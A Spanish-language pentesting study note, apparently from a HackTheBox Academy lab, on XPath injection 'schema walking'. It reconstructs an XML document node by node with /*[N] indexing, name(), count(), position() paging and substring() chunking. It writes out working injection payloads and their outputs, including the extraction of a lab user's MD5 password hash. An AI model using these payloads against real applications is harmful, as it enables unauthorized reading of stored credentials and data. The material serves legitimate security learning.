---
tags:
  - Web/Red-Team
  - XPath
  - Pentesting/Explotacion
Descripción: "Reconstruir el documento nodo a nodo cuando la salida está limitada: descubrir la profundidad, recorrer por índices y paginar con position()"
Fecha de actualización: 2026-12-27
Nota previa: "[[03 - Exfiltración de datos con XPath]]"
Nota siguiente: "[[05 - XPath ciega y basada en tiempo]]"
Area: "[[XPath Injection.base|XPath Injection]]"
---

El volcado directo con `| //text()` falla cuando la aplicación **limita la salida**: devuelve solo N resultados, muestra un único campo, o rompe al recibir un node-set de varios nodos. Entonces hay que reconstruir el documento **nodo a nodo**, recorriendo el árbol XML por índices. Dos vías, según qué parte de la consulta controles: manipular la **selección de nodos** (`/*[N]`) o el **predicado** (`position()`).

<mark style="background: #ADCCFFA6;">La técnica se llama *schema walking* y es el equivalente XPath de recorrer `information_schema` en SQLi</mark>, con una diferencia incómoda: en XML no hay catálogo de metadatos. El esquema hay que descubrirlo contando hijos y preguntando nombres.

# Paso 1: descubrir la profundidad del esquema

En caja negra no sabemos la profundidad del árbol. La averiguamos encadenando `/*[1]` (primer hijo, un nivel más abajo cada vez) hasta que aparezca un valor:

```text
f = fullstreetname | /*[1]                 → nada
f = fullstreetname | /*[1]/*[1]            → nada
f = fullstreetname | /*[1]/*[1]/*[1]       → nada
f = fullstreetname | /*[1]/*[1]/*[1]/*[1]  → 01ST ST   ← profundidad 4
```

<mark style="background: #ADCCFFA6;">`/*[1]` selecciona el primer nodo elemento hijo; cada `/*[1]` adicional baja un nivel</mark>. Cuando la respuesta deja de estar vacía, esa es la profundidad de **esa rama** (no del documento: ver el aviso más abajo).

> [!important]+ Por qué devuelve "nada" y no un error
> Un nodo elemento sin nodos texto propios devuelve la cadena vacía, no un error. Eso es lo que hace que el tanteo funcione como oráculo binario: <mark style="background: #8000E1A6;">vacío = "sigo en una rama intermedia", valor = "he llegado a una hoja"</mark>. Y pasarse de profundidad también devuelve vacío, así que el método no se rompe si te excedes — solo tienes que distinguir "aún no" de "me pasé", y para eso sirve que el primer valor aparezca.

# Paso 2: conocer los nombres, no solo los índices

Navegar por índices funciona, pero produce datos sin contexto: sabes que `/*[1]/*[2]/*[1]/*[1]` vale `htb-stdnt`, no que sea un `username`. <mark style="background: #FFB86CA6;">La función `name()` convierte el mapa de índices en un esquema legible</mark>:

```text
f = x | name(/*[1])                    → dataset        ← nodo raíz
f = x | name(/*[1]/*[1])               → streets
f = x | name(/*[1]/*[2])               → users
f = x | name(/*[1]/*[2]/*[1])          → group
f = x | name(/*[1]/*[2]/*[1]/*[1])     → user
f = x | name(/*[1]/*[2]/*[1]/*[1]/*[1])→ username
```

Y `count()` te dice cuántos hermanos hay en cada nivel, de modo que sabes cuándo parar de iterar en vez de descubrirlo a base de respuestas vacías:

```text
f = x | count(/*[1]/*)                 → 2    ← la raíz tiene 2 hijos: streets y users
f = x | count(/*[1]/*[2]/*[1]/*)       → 14   ← hay 14 usuarios
f = x | count(/*[1]/*[2]/*[1]/*[1]/*)  → 3    ← cada usuario tiene 3 campos
```

> [!success]+ Tres consultas que sustituyen a cincuenta
> `name()` + `count()` en los dos o tres primeros niveles te dan el **mapa completo** del documento en una decena de peticiones. A partir de ahí la extracción es dirigida: `//user/password/text()` en vez de `/*[1]/*[2]/*[1]/*[1]/*[2]`. <mark style="background: #FF5582A6;">Empezar por el mapa y no por los datos es lo que separa diez minutos de dos horas</mark>, y además reduce drásticamente el número de peticiones registradas.

# Paso 3: recorrer los nodos (*walking*)

Fijada la profundidad, se itera el **último** índice para leer los hermanos, y el **penúltimo** para saltar al siguiente registro:

```text
.../*[1]/*[1]/*[1]/*[1]  → 01ST ST     (nombre largo)
.../*[1]/*[1]/*[1]/*[2]  → 01ST        (nombre corto)
.../*[1]/*[1]/*[1]/*[3]  → street_type
.../*[1]/*[1]/*[1]/*[4]  → No Results  ← fin de este registro
.../*[1]/*[1]/*[2]/*[1]  → 02ND AVE    ← siguiente registro
```

> [!warning]+ El árbol no tiene profundidad uniforme
> Las ramas cuelgan a distinta profundidad, y este es el punto donde más gente abandona creyendo que ya lo ha visto todo. En el ejemplo, `street` está en `/dataset/streets/street` pero `user` está más abajo, en `/dataset/users/group/user`. <mark style="background: #FFB86CA6;">Los datos jugosos (usuarios, hashes) suelen estar en la rama que el volcado directo no alcanza</mark>. Cambiando a la segunda rama (`/*[1]/*[2]/...`) y bajando llegamos a ellos:

```text
.../*[1]/*[2]/*[1]/*[1]/*[1]  → htb-stdnt                          (username)
.../*[1]/*[2]/*[1]/*[1]/*[2]  → 295362c2618a05ba3899904a6a3f5bc0   (hash MD5)
.../*[1]/*[2]/*[1]/*[1]/*[3]  → HackTheBox Academy Student Account (descripción)
```

<mark style="background: #8000E1A6;">Mapeando índices reconstruyes el documento entero</mark>, incluidos los nodos que el `//text()` no revelaba por estar en ramas profundas. El `count(/*[1]/*)` del paso 2 es justo lo que te avisa de que hay una segunda rama.

# Paso 4: vía predicado — `position()`

Si la aplicación **no** permite tocar la parte de selección de nodos (solo el predicado), se pagina con `position()`:

```xpath
/a/b/c[contains(d/text(), '') and (position()>0) and ('1'='1')]/fullstreetname
```

Devuelve los primeros resultados que quepan en el límite de la aplicación. Subiendo el umbral (`position()>5`, `position()>10`…) se recorre todo el conjunto.

<mark style="background: #FFB8EBA6;">El tamaño del salto no lo eliges tú: lo marca el límite de la propia aplicación</mark>. Determínalo primero —cuenta cuántos resultados devuelve una consulta universalmente verdadera— y usa ese número como paso. Si saltas de más, te pierdes registros silenciosamente; si saltas de menos, duplicas peticiones.

```text
' or ('1'='1   → devuelve 5 resultados  ← el límite de la app es 5
position()>5   → resultados 6-10
position()>10  → resultados 11-15
```

# Paso 5: cuando la salida es un único valor

El caso más restrictivo: la app muestra **un** valor, no una lista. Las funciones de agregación lo resuelven, porque devuelven un escalar:

| Consulta | Devuelve |
| - | - |
| `count(//user)` | cuántos usuarios hay |
| `name(/*[1])` | el nombre del nodo raíz |
| `string-length(//user[1]/password/text())` | la longitud del hash |
| `substring(//user[1]/password/text(),1,10)` | los 10 primeros caracteres |
| `concat(name(/*[1]),'/',name(/*[1]/*[1]))` | <mark style="background: #FFB86CA6;">dos niveles del esquema en una petición</mark> |

<mark style="background: #FF5582A6;">`substring()` sobre un único campo de salida es extracción in-band paginada</mark>: no es ciega (ves el dato), pero la lees en trozos. Mucho más rápido que el oráculo booleano de la nota siguiente, y conviene agotar esta vía antes de pasar a aquella.

```text
substring(//user[1]/password/text(),1,20)   → 295362c2618a05ba3899
substring(//user[1]/password/text(),21,20)  → 904a6a3f5bc0
```

> [!important]+ Automatiza, pero mapea primero
> El walking a mano es tedioso y propenso a errores: <mark style="background: #FF5582A6;">en un caso real, script obligatorio</mark> (un bucle que incrementa índices y parsea la respuesta). Es exactamente lo que automatiza [`XCat`](https://github.com/orf/xcat) → ver [[07 - Arsenal de herramientas XPath]], con la salvedad de que lleva años sin mantenimiento. Pero el orden importa: **primero `name()` y `count()` para tener el mapa, después el script dirigido**. Un script que recorre índices a ciegas gasta diez veces más peticiones que uno que sabe dónde están los usuarios.
>
> Y cuando la respuesta **no** refleja el dato extraído —solo cambia entre "hay resultado / no hay"— pasamos a la [[05 - XPath ciega y basada en tiempo|explotación ciega]].

> [!info]+ Fuentes
> Funciones de nodo y cadena: [XPath 1.0 §4 (W3C)](https://www.w3.org/TR/1999/REC-xpath-19991116/#corelib) · [HackTricks — XPATH injection](https://book.hacktricks.wiki/en/pentesting-web/xpath-injection.html) · [PayloadsAllTheThings — XPATH Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/XPATH%20Injection/).
